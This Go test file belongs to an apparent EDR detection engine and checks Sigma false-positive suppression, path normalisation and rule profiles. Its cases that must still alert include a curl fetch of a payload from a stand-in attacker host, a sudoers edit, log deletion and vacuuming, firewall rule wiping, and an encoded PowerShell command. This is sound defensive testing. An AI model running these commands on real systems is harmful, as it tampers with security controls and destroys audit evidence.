package detection

import (
	"context"
	"testing"

	pb "sentinel/pkg/common"
)

func TestNormalizeWindowsDevicePath(t *testing.T) {
	tests := []struct {
		in   string
		want string
	}{
		{
			in:   `\Device\HarddiskVolume2\Windows\System32\conhost.exe`,
			want: `C:\Windows\System32\conhost.exe`,
		},
		{
			in:   `\Device\HarddiskVolume3\Program Files\PowerShell\7\pwsh.exe`,
			want: `C:\Program Files\PowerShell\7\pwsh.exe`,
		},
		{
			in:   `C:\Windows\System32\cmd.exe`,
			want: `C:\Windows\System32\cmd.exe`,
		},
		{
			in:   `/usr/bin/bash`,
			want: `/usr/bin/bash`,
		},
	}
	for _, tt := range tests {
		if got := normalizeWindowsDevicePath(tt.in); got != tt.want {
			t.Fatalf("normalizeWindowsDevicePath(%q) = %q, want %q", tt.in, got, tt.want)
		}
	}
}

func TestIsBenignLocalSigmaException_DumpFalsePositives(t *testing.T) {
	tests := []struct {
		name string
		rule *SigmaRule
		proc *pb.ProcessEvent
		want bool
	}{
		{
			name: "localhost curl healthcheck suppressed",
			rule: &SigmaRule{ID: "ea34fb97-e2c4-4afb-810f-785e4459b194", Source: RuleSourceLocal, Status: "test"},
			proc: &pb.ProcessEvent{Name: "curl", Path: "/usr/bin/curl", CommandLine: "curl -fs http://localhost:3000/api/trpc/settings.health"},
			want: true,
		},
		{
			name: "external curl NOT suppressed",
			rule: &SigmaRule{ID: "ea34fb97-e2c4-4afb-810f-785e4459b194", Source: RuleSourceLocal, Status: "test"},
			proc: &pb.ProcessEvent{Name: "curl", Path: "/usr/bin/curl", CommandLine: "curl -fs http://evil.example/payload.sh"},
			want: false,
		},
		{
			name: "flock suppressed for pnscan rule",
			rule: &SigmaRule{ID: "97de11cd-4b67-4abf-9a8b-1020e670aa9e", Source: RuleSourceLocal, Status: "test"},
			proc: &pb.ProcessEvent{Name: "flock", Path: "/usr/bin/flock", CommandLine: "flock -w 3600 3"},
			want: true,
		},
		{
			name: "apt-key chmod suppressed",
			rule: &SigmaRule{ID: "6419afd1-3742-47a5-a7e6-b50386cd15f8", Source: RuleSourceLocal, Status: "test"},
			proc: &pb.ProcessEvent{Name: "chmod", Path: "/usr/bin/chmod", CommandLine: "chmod 700 /tmp/apt-key-gpghome.7GMVspUbux"},
			want: true,
		},
		{
			name: "journalctl rotate suppressed",
			rule: &SigmaRule{ID: "3fcc9b35-39e4-44c0-a2ad-9e82b6902b31", Source: RuleSourceLocal, Status: "test"},
			proc: &pb.ProcessEvent{Name: "journalctl", Path: "/usr/bin/journalctl", CommandLine: "journalctl --rotate"},
			want: true,
		},
		{
			name: "journalctl vacuum NOT suppressed",
			rule: &SigmaRule{ID: "3fcc9b35-39e4-44c0-a2ad-9e82b6902b31", Source: RuleSourceLocal, Status: "test"},
			proc: &pb.ProcessEvent{Name: "journalctl", Path: "/usr/bin/journalctl", CommandLine: "journalctl --vacuum-time=1s"},
			want: false,
		},
		{
			name: "MSFT_FileShare CDXML suppressed",
			rule: &SigmaRule{ID: "66a4d409-451b-4151-94f4-a55d559c49b0", Source: RuleSourceLocal, Status: "test"},
			proc: &pb.ProcessEvent{Name: "powershell_scriptblock", CommandLine: "ROOT/Microsoft/Windows/Storage/MSFT_FileShare FileShare.cdxml-Help.xml"},
			want: true,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			ev := &pb.Event{EventData: &pb.Event_Process{Process: tt.proc}}
			if got := isBenignLocalSigmaException(tt.rule, ev, map[string]interface{}{}); got != tt.want {
				t.Fatalf("got %v, want %v", got, tt.want)
			}
		})
	}
}

func TestShouldSkipLocalRuleByProfile(t *testing.T) {
	t.Setenv("SENTINEL_SIGMA_PROFILE", "")
	if !shouldSkipLocalRuleByProfile(&SigmaRule{Source: RuleSourceLocal, Level: "low", Status: "stable"}) {
		t.Fatal("balanced profile should skip local low rules")
	}
	if !shouldSkipLocalRuleByProfile(&SigmaRule{Source: RuleSourceLocal, Level: "informational", Status: "stable"}) {
		t.Fatal("balanced profile should skip local informational rules")
	}
	if !shouldSkipLocalRuleByProfile(&SigmaRule{Source: RuleSourceLocal, Level: "medium", Status: "experimental"}) {
		t.Fatal("balanced profile should skip local experimental medium rules")
	}
	if shouldSkipLocalRuleByProfile(&SigmaRule{Source: RuleSourceLocal, Level: "high", Status: "experimental"}) {
		t.Fatal("balanced profile must keep high rules")
	}
	if shouldSkipLocalRuleByProfile(&SigmaRule{Source: RuleSourceBuiltin, Level: "low", Status: "experimental"}) {
		t.Fatal("balanced profile must never skip builtin rules")
	}
	t.Setenv("SENTINEL_SIGMA_PROFILE", "all")
	if shouldSkipLocalRuleByProfile(&SigmaRule{Source: RuleSourceLocal, Level: "low", Status: "experimental"}) {
		t.Fatal("all profile must evaluate every local rule")
	}
}

func TestSigma_NotQuantifierOverUnpopulatedFields(t *testing.T) {
	rule := parseRule(t, `
title: LOLBIN Execution From Abnormal Drive
id: d4ca7c59-e9e4-42d8-bf57-91a776efcb87
status: test
level: medium
logsource:
    category: process_creation
    product: windows
detection:
    selection:
        Image|endswith:
            - '\rundll32.exe'
            - '\wscript.exe'
    filter_main_currentdirectory:
        CurrentDirectory|contains: 'C:\'
    filter_main_empty:
        CurrentDirectory: ''
    filter_main_null:
        CurrentDirectory: null
    condition: selection and not 1 of filter_main_*
`)
	rule.Source = RuleSourceLocal
	eng := NewDetectionEngine()
	eng.sigmaRules = []SigmaRule{*rule}
	eng.compile()

	ev := &pb.Event{
		EventId:   "proc-1",
		HostId:    "win-1",
		EventType: pb.EventType_EVENT_TYPE_PROCESS,
		EventData: &pb.Event_Process{Process: &pb.ProcessEvent{
			Name: "rundll32.exe",
			Path: `C:\Windows\System32\rundll32.exe`,
		}},
	}
	alerts, err := eng.EvaluateEvent(context.Background(), ev, "windows")
	if err != nil {
		t.Fatal(err)
	}
	if len(alerts) != 0 {
		t.Fatalf("expected 0 alerts when CurrentDirectory is unpopulated, got %v", alertIDs(alerts))
	}

	alerts, err = eng.EvaluateEventWithContext(context.Background(), ev, "windows", map[string]interface{}{
		"current_directory": `D:\mount\`,
	})
	if err != nil {
		t.Fatal(err)
	}
	if len(alerts) != 1 || alerts[0].RuleID != "d4ca7c59-e9e4-42d8-bf57-91a776efcb87" {
		t.Fatalf("expected 1 alert when CurrentDirectory is D:\\mount\\, got %v", alertIDs(alerts))
	}
}

func TestIsBenignLocalSigmaException_20270101FalsePositives(t *testing.T) {
	tests := []struct {
		name string
		rule *SigmaRule
		ev   *pb.Event
		data map[string]interface{}
		want bool
	}{
		{
			name: "telegram node.exe in Program Files suppressed",
			rule: &SigmaRule{ID: "c64c5175-5189-431b-a55e-6d9882158251", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Network{Network: &pb.NetworkEvent{Protocol: "dns", RemoteAddress: "api.telegram.org", ProcessName: `C:\Program Files\nodejs\node.exe`}}},
			data: map[string]interface{}{"path": `C:\Program Files\nodejs\node.exe`},
			want: true,
		},
		{
			name: "telegram powershell NOT suppressed",
			rule: &SigmaRule{ID: "c64c5175-5189-431b-a55e-6d9882158251", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Network{Network: &pb.NetworkEvent{Protocol: "dns", RemoteAddress: "api.telegram.org", ProcessName: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`}}},
			data: map[string]interface{}{"path": `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`},
			want: false,
		},
		{
			name: "telegram binary in Temp NOT suppressed",
			rule: &SigmaRule{ID: "c64c5175-5189-431b-a55e-6d9882158251", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Network{Network: &pb.NetworkEvent{Protocol: "dns", RemoteAddress: "api.telegram.org", ProcessName: `C:\Users\Admin\AppData\Local\Temp\bot.exe`}}},
			data: map[string]interface{}{"path": `C:\Users\Admin\AppData\Local\Temp\bot.exe`},
			want: false,
		},
		{
			name: "PSScriptPolicyTest empty creator suppressed",
			rule: &SigmaRule{ID: "1027d292-dd87-4a1a-8701-2abe04d7783c", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Hash{Hash: &pb.HashEvent{FilePath: `C:\Users\Admin\AppData\Local\Temp\__PSScriptPolicyTest_abc.ps1`}}},
			data: map[string]interface{}{},
			want: true,
		},
		{
			name: "PSScriptPolicyTest populated creator NOT suppressed",
			rule: &SigmaRule{ID: "1027d292-dd87-4a1a-8701-2abe04d7783c", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Hash{Hash: &pb.HashEvent{FilePath: `C:\Users\Admin\AppData\Local\Temp\__PSScriptPolicyTest_abc.ps1`}}},
			data: map[string]interface{}{"path": `C:\Temp\evil.exe`},
			want: false,
		},
		{
			name: "sshd normal child suppressed",
			rule: &SigmaRule{ID: "7d6d30b8-5b91-4b90-a891-46cccaf29598", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Process{Process: &pb.ProcessEvent{Name: "sshd.exe", Path: `C:\Windows\System32\OpenSSH\sshd.exe`, ParentName: "sshd.exe"}}},
			want: true,
		},
		{
			name: "ssh ProxyCommand NOT suppressed",
			rule: &SigmaRule{ID: "7d6d30b8-5b91-4b90-a891-46cccaf29598", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Process{Process: &pb.ProcessEvent{Name: "ssh.exe", Path: `C:\Windows\System32\OpenSSH\ssh.exe`, CommandLine: `ssh -o ProxyCommand=calc.exe host`}}},
			want: false,
		},
		{
			name: "OpenConsole headless ConPTY suppressed",
			rule: &SigmaRule{ID: "814c95cc-8192-4378-a70a-f1aafd877af1", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Process{Process: &pb.ProcessEvent{Name: "OpenConsole.exe", Path: `C:\Users\Admin\AppData\Local\Programs\herdr-core\conpty\x64\OpenConsole.exe`, CommandLine: `"OpenConsole.exe" --headless --width 203 --height 50 --signal 0x230 --server 0x228`}}},
			want: true,
		},
		{
			name: "sed read-only suppressed",
			rule: &SigmaRule{ID: "86157017-c2b1-4d4a-8c33-93b8e67e4af4", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Process{Process: &pb.ProcessEvent{Name: "sed", Path: `/usr/bin/sed`, CommandLine: `/usr/bin/sed -n s/^driver: //p`}}},
			want: true,
		},
		{
			name: "sed -i NOT suppressed",
			rule: &SigmaRule{ID: "86157017-c2b1-4d4a-8c33-93b8e67e4af4", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Process{Process: &pb.ProcessEvent{Name: "sed", Path: `/usr/bin/sed`, CommandLine: `/usr/bin/sed -i s/a/b/ /etc/sudoers`}}},
			want: false,
		},
		{
			name: "netsh Sentinel VPatch delete suppressed",
			rule: &SigmaRule{ID: "1a5fefe6-734f-452e-a07d-fc1c35bce4b2", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Process{Process: &pb.ProcessEvent{Name: "netsh.exe", Path: `C:\Windows\System32\netsh.exe`, CommandLine: `netsh advfirewall firewall delete rule "name=Sentinel VPatch geo-1-in"`}}},
			want: true,
		},
		{
			name: "netsh Sentinel Isolate add suppressed",
			rule: &SigmaRule{ID: "cd5cfd80-aa5f-44c0-9c20-108c4ae12e3c", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Process{Process: &pb.ProcessEvent{Name: "netsh.exe", Path: `C:\Windows\System32\netsh.exe`, CommandLine: `netsh advfirewall firewall add rule "name=Sentinel Isolate Allow Server Out" dir=out action=allow remoteip=192.168.1.135`}}},
			want: true,
		},
		{
			name: "netsh arbitrary delete NOT suppressed",
			rule: &SigmaRule{ID: "1a5fefe6-734f-452e-a07d-fc1c35bce4b2", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Process{Process: &pb.ProcessEvent{Name: "netsh.exe", Path: `C:\Windows\System32\netsh.exe`, CommandLine: `netsh advfirewall firewall delete rule name=all`}}},
			want: false,
		},
		{
			name: "dokploy /tmp/ zip backup suppressed",
			rule: &SigmaRule{ID: "30bcce26-51c5-49f2-99c8-7b59e3af36c7", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Process{Process: &pb.ProcessEvent{Name: "dash", Path: `/usr/bin/dash`, CommandLine: `/bin/sh -c cd /tmp/dokploy-backup-9Gr6Lj && zip -r backup.zip *.sql filesystem/`}}},
			want: true,
		},
		{
			name: "PowerShell UTF-8 console helper suppressed",
			rule: &SigmaRule{ID: "87e3c4e8-a6a8-4ad9-bb4f-46e7ff99a180", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Process{Process: &pb.ProcessEvent{Name: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, CommandLine: `powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command "$ErrorActionPreference = 'SilentlyContinue' [Console]::OutputEncoding = [System.Text.Encoding]::UTF8"`}}},
			want: true,
		},
		{
			name: "Microsoft PowerShell module manifest suppressed",
			rule: &SigmaRule{ID: "1139d2e2-84b1-4226-b445-354492eba8ba", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Process{Process: &pb.ProcessEvent{Name: "powershell_scriptblock", CommandLine: `@{ GUID = "1DA87E53-152B-403E-98DC-74D7B4D63D59" Author = "PowerShell" CompanyName = "Microsoft Corporation" Copyright = "Copyright (c) Microsoft Corporation." }`}}},
			want: true,
		},
		{
			name: "pwsh -Command with node -e suppressed",
			rule: &SigmaRule{ID: "fb843269-508c-4b76-8b8d-88679db22ce7", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Process{Process: &pb.ProcessEvent{Name: "pwsh.exe", Path: `C:\Program Files\PowerShell\7\pwsh.exe`, CommandLine: `"pwsh.exe" -NoLogo -Command "node -e \"console.log(1)\""`}}},
			want: true,
		},
		{
			name: "pwsh -enc NOT suppressed",
			rule: &SigmaRule{ID: "fb843269-508c-4b76-8b8d-88679db22ce7", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Process{Process: &pb.ProcessEvent{Name: "pwsh.exe", Path: `C:\Program Files\PowerShell\7\pwsh.exe`, CommandLine: `"pwsh.exe" -Command "x" -enc AAAA`}}},
			want: false,
		},
		{
			name: "cmd.exe quote-escaped ^^^\" suppressed",
			rule: &SigmaRule{ID: "a77c1610-fc73-4019-8e29-0f51efc04a51", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Process{Process: &pb.ProcessEvent{Name: "cmd.exe", Path: `C:\Windows\System32\cmd.exe`, CommandLine: `C:\Windows\system32\cmd.exe /q /d /s /c "medusa ^^^"build^^^""`}}},
			want: true,
		},
		{
			name: "sentinel-agent.exe.old suppressed",
			rule: &SigmaRule{ID: "c09dad97-1c78-4f71-b127-7edb2b8e491a", Source: RuleSourceLocal, Status: "test"},
			ev:   &pb.Event{EventData: &pb.Event_Process{Process: &pb.ProcessEvent{Name: "sentinel-agent.exe", Path: `C:\Program Files\SentinelEDR\sentinel-agent.exe.old`}}},
			want: true,
		},
		{
			name: "rm rotated aide log archive suppressed (stable rule)",
			rule: &SigmaRule{ID: "80915f59-9b56-4616-9de0-fd0dea6c12fe", Source: RuleSourceLocal, Status: "stable"},
			ev:   &pb.Event{EventData: &pb.Event_Process{Process: &pb.ProcessEvent{Name: "rm", Path: `/usr/bin/rm`, CommandLine: `rm -f -- /var/log/aide//aide.log.6 /var/log/aide//aide.log.6.gz`}}},
			want: true,
		},
		{
			name: "rm -rf /var/log NOT suppressed",
			rule: &SigmaRule{ID: "80915f59-9b56-4616-9de0-fd0dea6c12fe", Source: RuleSourceLocal, Status: "stable"},
			ev:   &pb.Event{EventData: &pb.Event_Process{Process: &pb.ProcessEvent{Name: "rm", Path: `/usr/bin/rm`, CommandLine: `rm -rf /var/log/auth.log`}}},
			want: false,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			data := tt.data
			if data == nil {
				data = map[string]interface{}{}
			}
			if got := isBenignLocalSigmaException(tt.rule, tt.ev, data); got != tt.want {
				t.Fatalf("got %v, want %v", got, tt.want)
			}
		})
	}
}

func TestEvaluateAgentFIMEvent_SoftLandingDeletedSuppressed(t *testing.T) {
	ephemeral := &pb.Event{
		EventId:   "fim-sl-1",
		HostId:    "win-1",
		EventType: pb.EventType_EVENT_TYPE_HASH,
		EventData: &pb.Event_Hash{Hash: &pb.HashEvent{
			FilePath:    `C:\Windows\System32\Tasks\SoftLanding\S-1-5-21-3800417434-517266031-2790219964-1000\SoftLandingTriggerTask-128000000001615609-render-{a3f1a019-743a-465d-9001-a49b42776931}`,
			ProcessName: "fim:deleted|high|",
		}},
	}
	if alerts := evaluateAgentFIMEvent(ephemeral); len(alerts) != 0 {
		t.Fatalf("expected SoftLanding deletion suppressed, got %+v", alerts)
	}

	normal := &pb.Event{
		EventId:   "fim-norm-1",
		HostId:    "win-1",
		EventType: pb.EventType_EVENT_TYPE_HASH,
		EventData: &pb.Event_Hash{Hash: &pb.HashEvent{
			FilePath:    `C:\Windows\System32\Tasks\CustomBackupTask`,
			ProcessName: "fim:deleted|high|",
		}},
	}
	if alerts := evaluateAgentFIMEvent(normal); len(alerts) != 1 {
		t.Fatalf("expected normal task deletion to alert, got %+v", alerts)
	}
}
